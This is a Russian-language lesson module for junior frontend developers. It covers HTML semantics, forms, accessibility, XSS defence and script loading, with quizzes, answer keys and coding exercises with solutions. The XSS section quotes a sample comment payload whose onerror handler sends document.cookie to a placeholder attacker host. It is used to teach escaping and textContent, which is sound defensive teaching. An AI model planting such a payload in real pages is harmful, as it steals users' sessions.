---
id: fe.htmlcss.html
title: HTML, семантика и формы
level: junior
tracks: [frontend, fullstack]
minutes: 40
order: 1
requires: [tools.ci.deploy]
quickCheck: [semantic-tags, block-inline, form-get-post, escape-xss]
testMinutes: 6
---

::::warmup

```quiz
id: warmup-div-soup
type: choice
prompt: Вся страница свёрстана из одних div и span. Внешне она выглядит нормально. Что с ней не так?
options:
  - "Браузер, поисковики и экранные дикторы не понимают, где меню, где основной текст, где кнопки: смысл есть только в оформлении"
  - "Ничего, div и span — правильный способ вёрстки"
  - "Страница будет загружаться в два раза дольше"
  - "Такая страница не откроется в мобильном браузере"
answer: 0
explain: |
  HTML описывает смысл содержимого. Семантические теги (`nav`, `main`, `button`) дают это знание браузеру и вспомогательным технологиям бесплатно.
```

::::

::::part Документ и семантика

### Что такое HTML

**HTML** (HyperText Markup Language) — язык разметки: он описывает **структуру и смысл** содержимого страницы. Как она выглядит, решает CSS, как ведёт себя — JavaScript.

Разметка состоит из **элементов**: открывающий тег, содержимое, закрывающий тег. У тега бывают **атрибуты**:

```html
<a href="/orders/42" class="link">Заказ №42</a>
```

Некоторые элементы **пустые** (void): у них нет содержимого и закрывающего тега — `<img>`, `<input>`, `<br>`, `<meta>`, `<link>`.

### Скелет документа

```html
<!DOCTYPE html>
<html lang="ru">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Магазин</title>
  <link rel="stylesheet" href="site.css">
</head>
<body>
  <h1>Каталог</h1>
  <script src="app.js" defer></script>
</body>
</html>
```

- `<!DOCTYPE html>` — включает стандартный режим отображения;
- `lang` — язык страницы: для дикторов и переводчиков;
- `head` — служебное: кодировка, заголовок вкладки, стили, метаданные;
- `viewport` — без него телефон покажет уменьшенную «настольную» страницу;
- `body` — то, что видит пользователь.

### Браузер строит DOM

Браузер читает HTML и строит **DOM** (Document Object Model) — дерево объектов, по одному на элемент. CSS применяется к этому дереву, JavaScript его читает и меняет. HTML прощает ошибки: незакрытый тег браузер закроет сам, но не обязательно там, где вы думали.

### Семантические теги

| Тег | Смысл |
|---|---|
| `header`, `footer` | шапка и подвал страницы или раздела |
| `nav` | навигация |
| `main` | основное содержимое (один на странице) |
| `article` | самостоятельный материал: статья, карточка товара |
| `section` | тематический раздел с заголовком |
| `aside` | второстепенное: боковая панель |
| `h1`–`h6` | заголовки по уровням |
| `ul`/`ol`/`li` | списки |
| `button` | кнопка — действие |
| `a` | ссылка — переход |

`div` и `span` — элементы **без смысла**, только для группировки ради оформления.

Почему это важно:

- **доступность**: экранный диктор объявляет «навигация», «кнопка», позволяет прыгать по заголовкам;
- **поведение даром**: `button` получает фокус с клавиатуры и нажимается Enter и пробелом, а `div` с обработчиком клика — нет;
- **поисковики** лучше понимают структуру.

### Блочные и строчные элементы

- **Блочные** (`div`, `p`, `h1`, `ul`, `section`) занимают всю ширину и начинаются с новой строки.
- **Строчные** (`span`, `a`, `strong`, `em`, `code`) идут в потоке текста и занимают ширину содержимого.

Это поведение по умолчанию — CSS его меняет (`display`).

```quiz
id: semantic-tags
type: choice
prompt: На странице есть элемент, который по клику отправляет заказ. Какой тег для него правильный?
options:
  - "button: это действие, у кнопки уже есть фокус с клавиатуры и нажатие Enter и пробелом"
  - "div с обработчиком клика"
  - "a без href"
  - "span с классом button"
answer: 0
explain: |
  Ссылка `a` — для перехода на другой адрес, кнопка — для действия. `div` придётся вручную учить фокусу, клавишам и роли для дикторов.
variants:
  - prompt: Какой тег обозначает основное содержимое страницы, без шапки, меню и подвала?
    options:
      - "main"
      - "section"
      - "body"
      - "article"
    explain: |
      `main` на странице один. Диктор позволяет сразу перейти к нему, пропустив навигацию.
```

```quiz
id: block-inline
type: choice
prompt: Чем блочный элемент отличается от строчного по умолчанию?
options:
  - "Блочный занимает всю ширину и начинается с новой строки, строчный идёт в потоке текста и занимает ширину содержимого"
  - "Блочный нельзя стилизовать"
  - "Строчный не может содержать текст"
  - "Разницы нет"
answer: 0
explain: |
  `p`, `div`, `h1` — блочные; `span`, `a`, `strong` — строчные. CSS-свойство `display` меняет это поведение.
variants:
  - prompt: Какой из элементов по умолчанию строчный?
    options:
      - "a"
      - "p"
      - "ul"
      - "section"
    explain: |
      Ссылка — часть текста, поэтому она строчная.
```

```quiz
id: void-elements
type: multi
prompt: Какие элементы пустые (void) — у них нет закрывающего тега?
options:
  - "img"
  - "input"
  - "br"
  - "p"
  - "button"
answer: [0, 1, 2]
explain: |
  У `img`, `input`, `br`, `meta`, `link` нет содержимого. `p` и `button` содержат текст и закрываются.
```

::::

::::part Ссылки, изображения и формы

### Ссылки и изображения

```html
<a href="https://example.com" target="_blank" rel="noopener">Документация</a>
<img src="cat.jpg" alt="Рыжий кот спит на клавиатуре" width="400" height="300">
```

- `alt` у картинки обязателен: его читает диктор, его видно, если картинка не загрузилась. Декоративной картинке ставят пустой `alt=""`, и диктор её пропускает.
- `width` и `height` позволяют браузеру зарезервировать место, и страница не «прыгает» при загрузке.
- `loading="lazy"` откладывает загрузку картинок за пределами экрана.

### Формы

```html
<form action="/search" method="get">
  <label for="q">Поиск</label>
  <input id="q" name="q" type="search" required minlength="2">
  <button type="submit">Найти</button>
</form>
```

- `action` — куда отправить, `method` — как.
- **GET** кладёт поля в адрес: `/search?q=ноутбук`. Подходит для поиска и фильтров: результат можно добавить в закладки, запрос не меняет данные.
- **POST** отправляет поля в теле запроса. Для действий, которые меняют данные: оформить заказ, войти.
- На сервер уходят только поля **с атрибутом `name`**: имя становится ключом.

### label

`<label for="q">` связывает подпись с полем: клик по подписи ставит фокус в поле, диктор читает подпись при фокусе. Поле без подписи — одна из самых частых ошибок доступности. `placeholder` подпись не заменяет: он исчезает при вводе.

### Типы полей и встроенная проверка

| Тип | Что даёт |
|---|---|
| `email`, `url`, `tel` | проверка формата и подходящая клавиатура на телефоне |
| `number`, `range` | числа, `min`, `max`, `step` |
| `date`, `time` | выбор даты и времени |
| `checkbox`, `radio` | флажки и выбор одного из (`radio` с одинаковым `name`) |
| `password` | скрытый ввод |
| `textarea`, `select` | многострочный текст и выпадающий список |

Атрибуты `required`, `minlength`, `maxlength`, `pattern`, `min`, `max` включают **проверку в браузере**: форма не отправится, пока поле неверно. Но это только удобство — **проверять всё равно нужно на сервере**: запрос можно отправить в обход формы.

### Кнопки в форме

`button` внутри формы по умолчанию имеет `type="submit"` и отправляет форму. Кнопке, которая должна делать что-то другое (открыть подсказку), нужен `type="button"` — частая причина «форма почему-то отправляется».

```quiz
id: form-get-post
type: choice
prompt: Форма фильтра товаров по цене и категории. Какой метод отправки подходит и почему?
options:
  - "GET: фильтр ничего не меняет, а параметры в адресе можно сохранить в закладках и отправить ссылкой"
  - "POST: GET небезопасен"
  - "POST: GET не умеет передавать числа"
  - "Неважно"
answer: 0
explain: |
  GET — для чтения, POST — для действий, меняющих данные. Пароли через GET не отправляют: они окажутся в адресе и в истории.
variants:
  - prompt: Какие поля формы попадут в отправленные данные?
    options:
      - "Только поля с атрибутом name"
      - "Все поля с атрибутом id"
      - "Все видимые поля"
      - "Только обязательные поля"
    explain: |
      `name` становится ключом в запросе: `q=ноутбук`. Поле без `name` не отправляется.
```

```quiz
id: button-type
type: choice
prompt: В форме есть кнопка «Показать пароль», и при нажатии на неё форма отправляется. Почему?
options:
  - "У button внутри формы тип по умолчанию submit; нужен type=\"button\""
  - "В браузере ошибка"
  - "Кнопка стоит не в том месте формы"
  - "Нужно убрать атрибут name у формы"
answer: 0
explain: |
  Кнопка без `type` в форме — кнопка отправки.
```

```quiz
id: server-validation
type: choice
prompt: В форме у поля возраста стоят min="18" и required. Нужна ли проверка на сервере?
options:
  - "Да: запрос можно отправить в обход формы, проверка в браузере — только удобство"
  - "Нет, браузер не даст отправить неверные данные"
  - "Только если форма отправляется методом GET"
  - "Нет, если поле type=\"number\""
answer: 0
explain: |
  Любой может отправить запрос из консоли, curl или изменить HTML через инструменты разработчика.
```

::::

::::part Доступность и безопасность

### Доступность

**Доступность** (a11y) — возможность пользоваться сайтом всем: с диктором, только с клавиатуры, с плохим зрением. Основное делает правильный HTML:

- семантические теги и иерархия заголовков (`h1` → `h2` → `h3`, без пропусков уровней);
- подписи `label` у полей, `alt` у картинок;
- всё работает с клавиатуры: Tab переходит по ссылкам, кнопкам и полям, фокус виден;
- достаточный контраст текста.

**ARIA**-атрибуты (`aria-label`, `aria-expanded`, `role`) дополняют HTML там, где семантики не хватает: например, `aria-label="Закрыть"` у кнопки с одной иконкой. Правило: **сначала нативный элемент**, ARIA — когда его нет. `<div role="button">` хуже, чем `<button>`.

### XSS

Если вставить в страницу текст пользователя как HTML, он может оказаться кодом:

```javascript
// Комментарий пользователя: <img src=x onerror="fetch('https://evil.example/?c=' + document.cookie)">
element.innerHTML = comment;    // код выполнится в браузере каждого, кто откроет страницу
element.textContent = comment;  // показан как текст, безопасно
```

Это **XSS** (cross-site scripting): чужой скрипт выполняется на вашем сайте с правами пользователя. Защита:

- выводить пользовательские данные **как текст** (`textContent`; фреймворки вроде React экранируют по умолчанию);
- если HTML собирается строкой — **экранировать** спецсимволы: `<` → `&lt;`, `>` → `&gt;`, `&` → `&amp;`, `"` → `&quot;`, `'` → `&#39;`;
- Content Security Policy — заголовок, запрещающий встроенные и чужие скрипты;
- куки сессии с флагом `HttpOnly` — скрипт их не прочитает.

### script: defer и async

Обычный `<script>` останавливает разбор HTML, пока скрипт не скачается и не выполнится. Поэтому:

- `defer` — скачивать параллельно, выполнить после разбора документа, по порядку;
- `async` — скачивать параллельно, выполнить сразу, как скачается, без порядка (для независимых скриптов вроде аналитики);
- `type="module"` — модули ведут себя как `defer`.

:::level middle

### Как браузер рисует страницу

HTML → DOM, CSS → CSSOM, вместе → дерево отрисовки → **layout** (расчёт размеров и позиций) → **paint** (рисование) → **composite** (сборка слоёв). Изменение размеров или положения вызывает повторный layout всего затронутого — дорого. Изменение `transform` и `opacity` часто обходится только сборкой слоёв, поэтому анимируют их.

Чтение размеров (`offsetHeight`) сразу после записи стилей заставляет браузер посчитать layout немедленно; чередование записи и чтения в цикле — **layout thrashing**, частая причина тормозов.

```quiz
id: layout-thrashing
type: choice
prompt: В цикле по 1000 элементам код меняет стиль элемента и сразу читает его offsetHeight. Почему это медленно?
options:
  - "Каждое чтение размера после записи заставляет браузер заново считать layout: 1000 пересчётов вместо одного"
  - "offsetHeight — асинхронное свойство"
  - "Стили применяются только после перезагрузки"
  - "Цикл в JavaScript всегда медленный"
answer: 0
explain: |
  Лучше сначала прочитать все размеры, потом всё записать: браузер посчитает layout один раз.
```

:::

```quiz
id: escape-xss
type: choice
prompt: Комментарий пользователя выводится через element.innerHTML = comment. Чем это опасно?
options:
  - "Если в комментарии HTML с обработчиком событий или скриптом, он выполнится в браузере каждого читателя (XSS)"
  - "Комментарий отобразится без переносов строк"
  - "innerHTML работает медленнее"
  - "Ничем"
answer: 0
explain: |
  Текст пользователя выводят через `textContent` или экранируют спецсимволы HTML.
variants:
  - prompt: Какое экранирование превращает текст пользователя в безопасный для вставки в HTML?
    options:
      - "< в &lt;, > в &gt;, & в &amp;, кавычки в &quot; и &#39;"
      - "Удалить все пробелы"
      - "Перевести текст в верхний регистр"
      - "Закодировать в Base64 и вставить как есть"
    explain: |
      После экранирования браузер покажет `<script>` как текст, а не выполнит.
```

```quiz
id: defer-async
type: choice
prompt: Три скрипта зависят друг от друга и должны выполниться по порядку после разбора страницы. Какой атрибут им подходит?
options:
  - "defer"
  - "async"
  - "Никакой, ставить в head без атрибутов"
  - "lazy"
answer: 0
explain: |
  `defer` сохраняет порядок и не блокирует разбор. `async` выполняет скрипты в порядке загрузки — непредсказуемо.
```

```quiz
id: aria-first
type: choice
prompt: Что лучше для кнопки закрытия диалога с иконкой крестика?
options:
  - "<button aria-label=\"Закрыть\"> с иконкой внутри"
  - "<div role=\"button\"> с иконкой"
  - "<span onclick> с иконкой"
  - "<img> с обработчиком клика"
answer: 0
explain: |
  Нативная кнопка даёт фокус и клавиши, а `aria-label` — название для диктора, которое иначе неоткуда взять.
```

::::

::::practice

```quiz
id: escape-task
type: code
lang: javascript
prompt: |
  Напишите `escapeHtml(text)`, которая заменяет `&`, `<`, `>`, `"` и `'` на `&amp;`, `&lt;`, `&gt;`, `&quot;` и `&#39;`, и `renderComments(comments)`, которая возвращает разметку списка комментариев: `<ul>` и для каждого комментария `<li><b>автор</b>: текст</li>`, всё без пробелов и переводов строк между тегами. Автор и текст экранируются. Пустой список — пустая строка.
starter: |
  function escapeHtml(text) {
  }

  function renderComments(comments) {
  }
tests: |
  assert.equal(escapeHtml(`<img src=x onerror="alert('hi')">`), "&lt;img src=x onerror=&quot;alert(&#39;hi&#39;)&quot;&gt;");
  assert.equal(escapeHtml("Tom & Jerry"), "Tom &amp; Jerry");
  assert.equal(escapeHtml("&lt;"), "&amp;lt;");
  assert.equal(renderComments([]), "");
  assert.equal(
    renderComments([{ author: "Аня", text: "Отлично" }, { author: "<script>", text: "1 < 2" }]),
    "<ul><li><b>Аня</b>: Отлично</li><li><b>&lt;script&gt;</b>: 1 &lt; 2</li></ul>");
solution: |
  function escapeHtml(text) {
    return String(text)
      .replaceAll("&", "&amp;")
      .replaceAll("<", "&lt;")
      .replaceAll(">", "&gt;")
      .replaceAll('"', "&quot;")
      .replaceAll("'", "&#39;");
  }

  function renderComments(comments) {
    if (comments.length === 0) return "";
    const items = comments.map(c => `<li><b>${escapeHtml(c.author)}</b>: ${escapeHtml(c.text)}</li>`);
    return `<ul>${items.join("")}</ul>`;
  }
explain: |
  `&` заменяется первым: иначе `&lt;`, полученный из `<`, превратился бы в `&amp;lt;`. Экранируется всё, что пришло от пользователя, включая имя автора. Фреймворки делают это сами, но когда HTML собирается строкой, это обязанность разработчика.
variants:
  - prompt: |
      Напишите `toQueryString(params)` — то, что форма с `method="get"` кладёт в адрес. `params` — объект: ключи и значения кодируются `encodeURIComponent`, пары `ключ=значение` соединяются `&`. Значение-массив даёт пару на каждый элемент (`tag=a&tag=b`). Поля со значением `null` и `undefined` пропускаются, `false` и `0` — нет. И `parseQueryString(query)` — обратно: строка (с `?` в начале или без) → объект; ключ, встретившийся несколько раз, даёт массив; `+` означает пробел.
    starter: |
      function toQueryString(params) {
      }

      function parseQueryString(query) {
      }
    tests: |
      assert.equal(toQueryString({ q: "ноутбук 15\"", page: 2 }), "q=%D0%BD%D0%BE%D1%83%D1%82%D0%B1%D1%83%D0%BA%2015%22&page=2");
      assert.equal(toQueryString({ tag: ["a", "b&c"], empty: null, none: undefined, flag: false, zero: 0 }), "tag=a&tag=b%26c&flag=false&zero=0");
      assert.equal(toQueryString({}), "");
      assert.equal(parseQueryString("?q=%D0%BA%D0%BE%D1%82+%D1%80%D1%8B%D0%B6%D0%B8%D0%B9&tag=a&tag=b&page=2"), { q: "кот рыжий", tag: ["a", "b"], page: "2" });
      assert.equal(parseQueryString(""), {});
    solution: |
      function toQueryString(params) {
        const pairs = [];
        for (const [key, value] of Object.entries(params)) {
          if (value === null || value === undefined) continue;
          for (const item of Array.isArray(value) ? value : [value]) {
            pairs.push(`${encodeURIComponent(key)}=${encodeURIComponent(item)}`);
          }
        }
        return pairs.join("&");
      }

      function parseQueryString(query) {
        const result = {};
        const text = query.startsWith("?") ? query.slice(1) : query;
        if (text === "") return result;
        for (const pair of text.split("&")) {
          const [rawKey, rawValue = ""] = pair.split("=");
          const key = decodeURIComponent(rawKey.replaceAll("+", " "));
          const value = decodeURIComponent(rawValue.replaceAll("+", " "));
          if (!(key in result)) result[key] = value;
          else if (Array.isArray(result[key])) result[key].push(value);
          else result[key] = [result[key], value];
        }
        return result;
      }
    explain: |
      Без кодирования символ `&` в значении разорвал бы пару, а пробел и кириллица сломали бы адрес. Значения из адреса всегда строки: `page` пришло как `"2"`. В браузере то же самое делает `URLSearchParams`.
```

```quiz
id: tags-task
type: code
lang: javascript
prompt: |
  Напишите `checkTags(html)` — проверку вложенности тегов. Теги ищутся регулярным выражением `/<\/?([a-zA-Z][a-zA-Z0-9]*)[^>]*>/g`; имена сравниваются без учёта регистра. Пустые элементы (`img`, `input`, `br`, `hr`, `meta`, `link`) не требуют закрытия, а тег вида `<x/>` считается самозакрытым. Вернуть `null`, если всё верно, иначе строку с первой ошибкой: `"unexpected </b>"` — закрывающий тег не совпал с последним открытым или открытого нет; `"unclosed <div>"` — в конце остался незакрытый тег (самый внутренний).
starter: |
  function checkTags(html) {
  }
tests: |
  assert.equal(checkTags('<div><p>Привет, <b>мир</b>!</p><img src="a.png"><br></div>'), null);
  assert.equal(checkTags("<ul><li>1</li><li>2</ul>"), "unexpected </ul>");
  assert.equal(checkTags("<p><b>жирный <i>курсив</b></i></p>"), "unexpected </b>");
  assert.equal(checkTags("<section><div>текст"), "unclosed <div>");
  assert.equal(checkTags("</span>"), "unexpected </span>");
  assert.equal(checkTags("<DIV><Custom/></div>"), null);
solution: |
  const voidElements = new Set(["img", "input", "br", "hr", "meta", "link"]);

  function checkTags(html) {
    const stack = [];
    for (const match of html.matchAll(/<\/?([a-zA-Z][a-zA-Z0-9]*)[^>]*>/g)) {
      const tag = match[0];
      const name = match[1].toLowerCase();
      if (tag.startsWith("</")) {
        if (stack.length === 0 || stack[stack.length - 1] !== name) return `unexpected </${name}>`;
        stack.pop();
      } else if (!voidElements.has(name) && !tag.endsWith("/>")) {
        stack.push(name);
      }
    }
    return stack.length === 0 ? null : `unclosed <${stack[stack.length - 1]}>`;
  }
explain: |
  Вложенные теги закрываются в обратном порядке открытия — это работа для стека. Браузер в таких случаях не падает, а молча «чинит» разметку по своим правилам, и DOM получается не тем, что задумано: поэтому незакрытые теги так трудно заметить.
variants:
  - prompt: |
      Напишите `checkHeadings(levels)` — проверку иерархии заголовков для доступности. `levels` — уровни заголовков по порядку на странице (`[1, 2, 3, 2]`). Вернуть массив проблем по порядку: первый заголовок не `1` → `"first heading is h2"` (с его уровнем); каждый следующий `h1` → `"extra h1 at 4"` (позиция с 1); переход на уровень больше чем на один глубже предыдущего → `"skipped level at 3: h2 -> h4"`. Пустой массив уровней — `["no headings"]`.
    starter: |
      function checkHeadings(levels) {
      }
    tests: |
      assert.equal(checkHeadings([1, 2, 3, 3, 2, 3]), []);
      assert.equal(checkHeadings([1, 2, 4, 2, 1]), ["skipped level at 3: h2 -> h4", "extra h1 at 5"]);
      assert.equal(checkHeadings([2, 3]), ["first heading is h2"]);
      assert.equal(checkHeadings([1, 3]), ["skipped level at 2: h1 -> h3"]);
      assert.equal(checkHeadings([]), ["no headings"]);
    solution: |
      function checkHeadings(levels) {
        if (levels.length === 0) return ["no headings"];
        const problems = [];
        if (levels[0] !== 1) problems.push(`first heading is h${levels[0]}`);
        for (let i = 1; i < levels.length; i++) {
          const level = levels[i];
          const previous = levels[i - 1];
          if (level === 1) problems.push(`extra h1 at ${i + 1}`);
          else if (level > previous + 1) problems.push(`skipped level at ${i + 1}: h${previous} -> h${level}`);
        }
        return problems;
      }
    explain: |
      Пользователи дикторов перемещаются по странице заголовками, как по оглавлению. Пропуск уровня (`h2` → `h4`) выглядит как потерянный раздел, а уровень заголовка выбирают по смыслу, а не по размеру шрифта: размер задаёт CSS. Возвращаться на уровень выше можно на любое число шагов.
```

::::

::::traps

- **`div` с обработчиком клика — не кнопка**: нет фокуса, клавиш и роли.
- **Ссылка — переход, кнопка — действие.**
- **`button` в форме по умолчанию `submit`.**
- **Поля без `name` не отправляются.**
- **`placeholder` не заменяет `label`.**
- **Проверка в браузере не заменяет проверку на сервере.**
- **Текст пользователя через `innerHTML` — XSS.**
- **`alt` обязателен**; у декоративной картинки — пустой.
- **`async` не сохраняет порядок скриптов**, `defer` сохраняет.

::::

::::summary

```quiz
id: html-recall
type: recall
prompt: Что нужно знать об HTML?
answer: |
  **Основы:** разметка смысла; элементы, атрибуты, пустые элементы (img, input, br); скелет документа: doctype, lang, meta charset и viewport, head/body; браузер строит DOM и исправляет ошибки по-своему.
  **Семантика:** header, nav, main, article, section, aside, footer, заголовки, списки; button — действие, a — переход; div/span — без смысла. Даёт доступность, поведение и понятность для поисковиков. Блочные и строчные элементы.
  **Формы:** action, method (GET — чтение, параметры в адресе; POST — изменение, тело), отправляются поля с name; label for; типы полей; required, pattern, min/max — только удобство, сервер проверяет сам; button по умолчанию submit.
  **Доступность и безопасность:** иерархия заголовков, alt, клавиатура, контраст; ARIA — когда нет нативного элемента; XSS: textContent и экранирование, CSP, HttpOnly; script defer/async/module.
  **Middle:** DOM + CSSOM → layout → paint → composite; анимировать transform и opacity; layout thrashing.
```

::::

::::test

```quiz
id: test-doctype
type: choice
part: "Документ и семантика"
prompt: Зачем в документе мета-тег viewport с width=device-width?
options:
  - "Чтобы на телефоне страница отображалась по ширине экрана, а не уменьшенной настольной версией"
  - "Чтобы страница открывалась быстрее"
  - "Чтобы задать кодировку"
  - "Чтобы включить JavaScript"
answer: 0
explain: |
  Без него мобильный браузер считает страницу шириной около 980 пикселей и уменьшает её.
```

```quiz
id: test-dom
type: choice
part: "Документ и семантика"
prompt: Что такое DOM?
options:
  - "Дерево объектов, которое браузер строит из HTML; CSS применяется к нему, JavaScript его читает и меняет"
  - "Язык стилей"
  - "Сервер, который отдаёт страницы"
  - "Формат картинок"
answer: 0
explain: |
  Изменения DOM из JavaScript сразу видны на странице.
```

```quiz
id: test-lang
type: choice
part: "Документ и семантика"
prompt: Зачем атрибут lang у элемента html?
options:
  - "Сообщает язык страницы: диктор выбирает произношение, браузер предлагает перевод"
  - "Задаёт язык программирования скриптов"
  - "Выбирает кодировку"
  - "Ни на что не влияет"
answer: 0
explain: |
  Русский текст, прочитанный английским голосом, невозможно понять.
```

```quiz
id: test-div-meaning
type: choice
part: "Документ и семантика"
prompt: Когда уместно использовать div?
options:
  - "Когда нужна группировка только для оформления и подходящего по смыслу тега нет"
  - "Всегда вместо section"
  - "Для кнопок"
  - "Для навигации"
answer: 0
explain: |
  `div` не несёт смысла — это нормально для обёрток раскладки.
```

```quiz
id: test-alt
type: choice
part: "Ссылки, изображения и формы"
prompt: Какой alt поставить у чисто декоративной картинки-разделителя?
options:
  - "Пустой: alt=\"\" — диктор её пропустит"
  - "alt=\"картинка\""
  - "Не ставить alt вовсе"
  - "Имя файла"
answer: 0
explain: |
  Без `alt` диктор может прочитать имя файла, а это шум.
```

```quiz
id: test-label
type: choice
part: "Ссылки, изображения и формы"
prompt: Что даёт связь label for="email" с полем id="email"?
options:
  - "Клик по подписи ставит фокус в поле, диктор читает подпись при фокусе"
  - "Поле становится обязательным"
  - "Поле отправляется на сервер"
  - "Проверяется формат email"
answer: 0
explain: |
  Также можно вложить поле внутрь `label`.
```

```quiz
id: test-radio
type: choice
part: "Ссылки, изображения и формы"
prompt: Как сделать группу переключателей radio, из которых можно выбрать только один?
options:
  - "Дать им одинаковый атрибут name"
  - "Дать им одинаковый id"
  - "Обернуть в div"
  - "Добавить required каждому"
answer: 0
explain: |
  Одинаковый `name` объединяет переключатели в группу.
```

```quiz
id: test-password-get
type: choice
part: "Ссылки, изображения и формы"
prompt: Почему форму входа с паролем не отправляют методом GET?
options:
  - "Пароль окажется в адресе: в истории браузера, логах серверов и заголовке Referer"
  - "GET не умеет передавать пароли"
  - "GET медленнее"
  - "Браузер запретит отправку"
answer: 0
explain: |
  Вход меняет состояние (создаёт сессию), поэтому это POST.
```

```quiz
id: test-heading-order
type: choice
part: "Доступность и безопасность"
prompt: Как правильно выбирать уровень заголовка?
options:
  - "По смыслу и вложенности разделов, без пропуска уровней; размер задаётся CSS"
  - "По нужному размеру шрифта"
  - "Всегда h1"
  - "Случайно"
answer: 0
explain: |
  По заголовкам дикторы строят оглавление страницы.
```

```quiz
id: test-textcontent
type: choice
part: "Доступность и безопасность"
prompt: Как безопасно показать в элементе строку, введённую пользователем?
options:
  - "element.textContent = text"
  - "element.innerHTML = text"
  - "document.write(text)"
  - "eval(text)"
answer: 0
explain: |
  `textContent` всегда вставляет текст, а не разметку.
```

```quiz
id: test-httponly
type: choice
part: "Доступность и безопасность"
prompt: Что даёт флаг HttpOnly у куки сессии?
options:
  - "JavaScript на странице не может её прочитать, поэтому XSS не украдёт сессию через document.cookie"
  - "Кука передаётся только по HTTP, без HTTPS"
  - "Кука не отправляется на сервер"
  - "Кука удаляется при закрытии вкладки"
answer: 0
explain: |
  Это смягчает последствия XSS, но не заменяет экранирование.
```

```quiz
id: test-transform-anim
type: choice
part: "Доступность и безопасность"
level: middle
prompt: Почему анимацию движения делают через transform, а не через left и top?
options:
  - "Изменение left и top вызывает пересчёт layout, а transform часто обрабатывается только на этапе сборки слоёв"
  - "left и top не анимируются"
  - "transform поддерживается только в Chrome"
  - "Разницы нет"
answer: 0
explain: |
  Пересчёт layout на каждом кадре — причина рывков анимации.
```

```quiz
id: test-csp
type: choice
part: "Доступность и безопасность"
level: middle
prompt: Как Content Security Policy защищает от XSS?
options:
  - "Заголовок ответа ограничивает источники скриптов и запрещает встроенные скрипты, поэтому внедрённый код не выполнится"
  - "Шифрует страницу"
  - "Экранирует текст автоматически"
  - "Блокирует все формы"
answer: 0
explain: |
  CSP — второй рубеж: даже если разметка с атакой попала на страницу, браузер откажется её выполнить.
```

::::
